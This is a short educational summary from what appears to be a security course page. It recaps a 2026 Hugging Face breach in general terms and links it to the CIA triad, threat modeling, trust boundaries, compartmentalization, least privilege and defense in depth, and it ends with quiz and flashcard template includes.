* The **2026 Hugging Face case** combines these ideas. A trusted proxy relayed forbidden traffic, stolen tokens passed authentication, unsafe parsing exposed files and allowed commands, and further privilege escalation reached machines and clusters. The CIA triad separates unauthorized reads, unauthorized changes, and service disruption. Threat modeling includes cooperating agents and indirect routes. **Trust boundaries** need enforced rules; **compartmentalization** contains risky parsing; **least privilege** limits the authority available after a compromise. Combining separately enforced controls is **defense in depth**.

# Quiz 

{% include flashcards.html id="security" %}

{% include quiz.html id="security" %}
